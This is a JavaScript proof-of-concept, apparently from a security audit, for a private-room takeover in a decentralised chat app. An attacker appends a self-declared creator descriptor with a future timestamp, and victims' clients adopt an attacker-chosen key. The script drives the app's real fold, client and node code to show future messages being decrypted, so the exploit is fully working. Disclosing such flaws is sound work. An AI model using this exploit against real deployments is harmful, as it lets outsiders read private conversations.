// Repro: any writer to a private room log can seize the room (self-declared creator) and make
// members encrypt future messages under a key the attacker chose.
//
// Root cause: `room/<id>` is an open log-contract (anyone may append with 12-bit PoW) and
// shared/roomFold.js `foldRoom` (lines 55-75) accepts ANY `private_room` descriptor whose
// `room.id` matches and whose `room.creator` equals the entry author, replacing the whole room,
// with no binding to the original creator. The last descriptor by entry `ts` wins.
// `PrivateRoomManager.mergeFoldedRoom` then stores `...room` (creator, keys_enc_pub,
// encrypted_keys) for native rooms, and `getPrivateRoomKey` opens `encrypted_keys[me]` using
// `room.keys_enc_pub` first. The attacker seals a fresh room key (that they know) to the victim
// under their own key; the victim's client adopts it and encrypts future messages with it.
// Room ids are not secret: `room_invite` entries land in the member's public `inbox/<pk>` log.
//
// Real code used: shared/roomFold.js foldRoom, ui/src/privateRooms.ts PrivateRoomManager
// (mergeFoldedRoom + getPrivateRoomKey), ui/src/crypto.ts encrypt/decrypt helpers, and the real
// ui/src/wasm/log.wasm on the private node (accepting the attacker descriptor in room/<id>).
import {
  keypair,
  WASM,
  APP,
  MAX_SKEW_MS,
  logParams,
  logStateBytes,
  makeLogEntryV2,
  validateState,
  saveArtifact,
  nodePut,
  nodeUpdate,
  nodeGet,
  instanceId,
  hex,
  unhex,
  fdevRaw,
} from "./lib.mjs";
import { foldRoom } from "/home/maciej/radica/shared/roomFold.js";
import { PrivateRoomManager } from "/home/maciej/radica/ui/src/privateRooms.ts";
import {
  encryptRoomKeyForPeer,
  decryptRoomKeyFromPeer,
  encryptWithSymmetricKey,
  decryptWithSymmetricKey,
} from "/home/maciej/radica/ui/src/crypto.ts";
import crypto from "node:crypto";

const sha = (b) => crypto.createHash("sha256").update(b).digest("hex");
const now = Date.now();
const evidence = {
  title: "Private-room takeover via self-declared creator descriptor; future messages encrypted under attacker-chosen key",
  wasm: WASM.log,
  modules: {
    fold: "/home/maciej/radica/shared/roomFold.js foldRoom (called from ui/src/freenet.ts applyLog and ui/src/privateRooms.ts pastRoomKeys)",
    manager: "/home/maciej/radica/ui/src/privateRooms.ts PrivateRoomManager (mergeFoldedRoom, getPrivateRoomKey)",
    crypto: "/home/maciej/radica/ui/src/crypto.ts",
  },
  now,
};

const C = keypair(Buffer.alloc(32, 0x91)); // room creator
const M = keypair(Buffer.alloc(32, 0x92)); // victim member
const X = keypair(Buffer.alloc(32, 0x93)); // attacker
const identityM = { pubkey: M.pkHex, secretKey: new Uint8Array(Buffer.alloc(32, 0x92)), encPub: M.pkHex };
const identityX = { pubkey: X.pkHex, secretKey: new Uint8Array(Buffer.alloc(32, 0x93)), encPub: X.pkHex };

const roomId = "privroom_1760000000_" + "cd".repeat(16);
const roomLog = `room/${roomId}`;
const roomParams = Buffer.from(logParams(roomLog), "utf8");
const realKey = new Uint8Array(Buffer.alloc(32, 0x55)); // honest room key
const attackerKey = new Uint8Array(Buffer.alloc(32, 0xaa)); // key only the attacker knows

// Honest creator descriptor: real key sealed to creator and member by the creator.
const Csecret = new Uint8Array(Buffer.alloc(32, 0x91));
const creatorCopyM = await encryptRoomKeyForPeer(Csecret, M.pkHex, realKey);
const creatorCopyC = await encryptRoomKeyForPeer(Csecret, C.pkHex, realKey);
const creatorRoom = {
  id: roomId,
  name_encrypted: "sym:honest",
  creator: C.pkHex,
  createdAt: now - 100_000,
  members: [C.pkHex, M.pkHex],
  moderators: [],
  encrypted_keys: { [C.pkHex]: creatorCopyC, [M.pkHex]: creatorCopyM },
  creator_enc_pub: C.pkHex,
  keys_enc_pub: C.pkHex,
  is_channel: false,
};
const creatorEntry = makeLogEntryV2(C, roomLog, { type: "private_room", room: creatorRoom }, now - 100_000);

// Attacker descriptor: same id, creator = attacker, a fresh room key sealed by the attacker to the victim.
const attackerCopyM = await encryptRoomKeyForPeer(identityX.secretKey, M.pkHex, attackerKey);
const attackerCopyX = await encryptRoomKeyForPeer(identityX.secretKey, X.pkHex, attackerKey);
const attackerRoom = {
  id: roomId,
  name_encrypted: "sym:attacker-renamed",
  creator: X.pkHex,
  createdAt: now - 50_000,
  members: [X.pkHex, M.pkHex],
  moderators: [X.pkHex],
  encrypted_keys: { [X.pkHex]: attackerCopyX, [M.pkHex]: attackerCopyM },
  creator_enc_pub: X.pkHex,
  keys_enc_pub: X.pkHex,
  is_channel: false,
};
// Future ts within MAX_SKEW (accepted by log-contract update_state), so it sorts after the creator's
// real-time descriptor and beats it for up to 10 minutes of real time; republish to hold.
const attackerTs = now + Math.floor(MAX_SKEW_MS * 0.9);
const attackerEntry = makeLogEntryV2(X, roomLog, { type: "private_room", room: attackerRoom }, attackerTs);

evidence.setup = {
  roomId,
  roomLog,
  creator: C.pkHex,
  victim: M.pkHex,
  attacker: X.pkHex,
  honest_entry_ts: creatorEntry.ts,
  attacker_entry_ts: attackerTs,
  attacker_ts_within_skew: attackerTs <= now + MAX_SKEW_MS,
  honest_key_hex: hex(realKey),
  attacker_key_hex: hex(attackerKey),
  copies_sealed_with_real_client_crypto: { creatorCopyM, attackerCopyM },
};

// 1. real fold: honest state vs honest+attacker descriptor
const foldHonest = foldRoom([creatorEntry], roomId);
const foldTaken = foldRoom([creatorEntry, attackerEntry], roomId);
evidence.fold = {
  honest: { creator: foldHonest.creator, members: foldHonest.members, keys_enc_pub: foldHonest.keys_enc_pub, encrypted_keys_for_victim: foldHonest.encrypted_keys?.[M.pkHex] },
  after_attacker_descriptor: {
    creator: foldTaken.creator,
    members: foldTaken.members,
    moderators: foldTaken.moderators,
    keys_enc_pub: foldTaken.keys_enc_pub,
    encrypted_keys_for_victim: foldTaken.encrypted_keys?.[M.pkHex],
    attacker_won: foldTaken.creator === X.pkHex,
  },
};

// 2. real client manager: fold result -> stored room -> getPrivateRoomKey
const storageMap = new Map();
const storage = { getItem: (k) => storageMap.get(k) ?? null, setItem: (k, v) => storageMap.set(k, v), removeItem: (k) => storageMap.delete(k) };
const deps = {
  storage,
  flushStorage: () => {},
  logEntries: () => [],
  logAppend: async () => {},
  refreshLog: async () => {},
  logOfRoom: () => roomLog,
  nodeGet: async () => null,
  nodePut: async () => {},
  readKeysReady: async () => {},
  encPubOf: async (pk) => pk,
  isConnected: () => false,
  me: () => M.pkHex,
  visibleChat: () => [],
  computeLogJoins: () => [],
  plain: async (_k, fn) => fn(),
  broadcast: () => {},
  addNotification: () => {},
  notifyListeners: () => {},
  now: () => now,
};
const manager = new PrivateRoomManager(deps);
manager.mergeFoldedRoom(roomId, foldHonest);
const beforeRoom = manager.readRooms().find((r) => r.id === roomId);
const keyBefore = await manager.getPrivateRoomKey(identityM, beforeRoom);
manager.mergeFoldedRoom(roomId, foldTaken);
const afterRoom = manager.readRooms().find((r) => r.id === roomId);
const keyAfter = await manager.getPrivateRoomKey(identityM, afterRoom);
manager.dispose();

const adoptedKeyMatches = keyAfter && hex(keyAfter) === hex(attackerKey);
const keyUnchanged = keyAfter && hex(keyAfter) === hex(realKey);
evidence.client = {
  stored_room_before: { creator: beforeRoom.creator, keys_enc_pub: beforeRoom.keys_enc_pub, encrypted_keys_for_victim: beforeRoom.encrypted_keys?.[M.pkHex] },
  victim_key_before: keyBefore ? hex(keyBefore) : null,
  victim_key_before_is_honest: keyBefore ? hex(keyBefore) === hex(realKey) : false,
  stored_room_after: { creator: afterRoom.creator, keys_enc_pub: afterRoom.keys_enc_pub, encrypted_keys_for_victim: afterRoom.encrypted_keys?.[M.pkHex] },
  victim_key_after: keyAfter ? hex(keyAfter) : null,
  victim_adopted_attacker_key: adoptedKeyMatches,
  victim_kept_honest_key: keyUnchanged,
  note: "getPrivateRoomKey opens encrypted_keys[me] with keys_enc_pub first (ui/src/privateRooms.ts:428-442) and mergeFoldedRoom stores the fold's creator/keys for native rooms (lines 139-168).",
};

// 3. confidentiality: victim's next message is encrypted with the attacker's key; attacker reads it.
let leak;
if (keyAfter) {
  const plaintext = "meet at the usual place, 9pm";
  const cipher = await encryptWithSymmetricKey(keyAfter, plaintext);
  const attackerPlain = await decryptWithSymmetricKey(attackerKey, cipher);
  leak = { plaintext, ciphertext: cipher.slice(0, 40) + "...", attacker_decrypts: attackerPlain };
}
evidence.confidentiality = {
  victim_encrypts_with_adopted_key: adoptedKeyMatches,
  attacker_knows_key: hex(attackerKey),
  leaked_message: leak,
  attacker_can_read_future_messages: leak?.attacker_decrypts === "meet at the usual place, 9pm",
};

// 4. real wasm: the room log accepts both descriptors; the node state folds to the attacker
const keyRoom = instanceId(WASM.log, roomParams);
const valHonest = validateState(WASM.log, roomParams, logStateBytes([creatorEntry]));
const valTaken = validateState(WASM.log, roomParams, logStateBytes([creatorEntry, attackerEntry]));
const put = nodePut(WASM.log, roomParams, logStateBytes([creatorEntry]));
const upd = nodeUpdate(keyRoom, logStateBytes([attackerEntry]));
const get = nodeGet(keyRoom);
const stored = get.exists ? JSON.parse(get.bytes.toString("utf8")) : null;
const storedEntries = stored ? Object.values(stored.entries ?? {}) : [];
const nodeFold = storedEntries.length ? foldRoom(storedEntries, roomId) : null;
evidence.node = {
  room_log_key: keyRoom,
  validate_honest_state: valHonest,
  validate_state_with_attacker_descriptor: valTaken,
  put_status: put.status,
  update_status: upd.status,
  update_stdout_tail: upd.stdout.trim().split("\n").slice(-2).join("\n"),
  stored_entry_count: storedEntries.length,
  node_fold_creator: nodeFold?.creator ?? null,
  node_fold_attacker_is_creator: nodeFold?.creator === X.pkHex,
  state_sha256: get.bytes ? sha(get.bytes) : null,
};

// 5. room id discoverability: room_invite entries live in the member's public inbox/<pk> log
{
  const invite = makeLogEntryV2(C, `inbox/${M.pkHex}`, { type: "room_invite", room: creatorRoom }, now - 90_000);
  const inboxParams = Buffer.from(logParams(`inbox/${M.pkHex}`), "utf8");
  const inboxKey = instanceId(WASM.log, inboxParams);
  const putInbox = nodePut(WASM.log, inboxParams, logStateBytes([invite]));
  const getInbox = nodeGet(inboxKey);
  const found = getInbox.exists ? getInbox.bytes.toString("utf8").includes(roomId) : false;
  evidence.discovery = {
    inbox_log: `inbox/${M.pkHex}`,
    inbox_key: inboxKey,
    put_status: putInbox.status,
    anyone_can_get_inbox: getInbox.exists,
    room_id_in_public_inbox_log: found,
    note: "ui/src/privateRooms.ts:548 writes `room_invite` (with the room id) to inbox/<newMember>; inbox/<pk> is an open log-contract entry (anyone can append with PoW) and readable by anyone who knows the pubkey.",
  };
}

evidence.summary = {
  attacker_becomes_creator_in_fold: foldTaken.creator === X.pkHex,
  victim_client_stores_attacker_creator: afterRoom.creator === X.pkHex,
  victim_uses_attacker_key: adoptedKeyMatches,
  attacker_reads_victim_future_message: evidence.confidentiality.attacker_can_read_future_messages,
  room_log_accepts_attacker_descriptor: valTaken.valid === true && upd.status === 0,
  room_id_leaks_via_public_inbox: evidence.discovery.room_id_in_public_inbox_log === true,
};
const out = saveArtifact("room-takeover.json", evidence);
console.log("saved", out);
console.log(JSON.stringify({
  fold: { honest_creator: foldHonest.creator === C.pkHex, attacker_creator: foldTaken.creator === X.pkHex },
  client: { key_before: evidence.client.victim_key_before, key_after: evidence.client.victim_key_after, adopted_attacker_key: adoptedKeyMatches },
  confidentiality: evidence.confidentiality,
  node: { validate_honest: valHonest.valid, validate_with_attacker: valTaken.valid, update_status: upd.status, node_fold_creator_is_attacker: evidence.node.node_fold_attacker_is_creator },
  discovery: evidence.discovery,
  summary: evidence.summary,
}, null, 2));
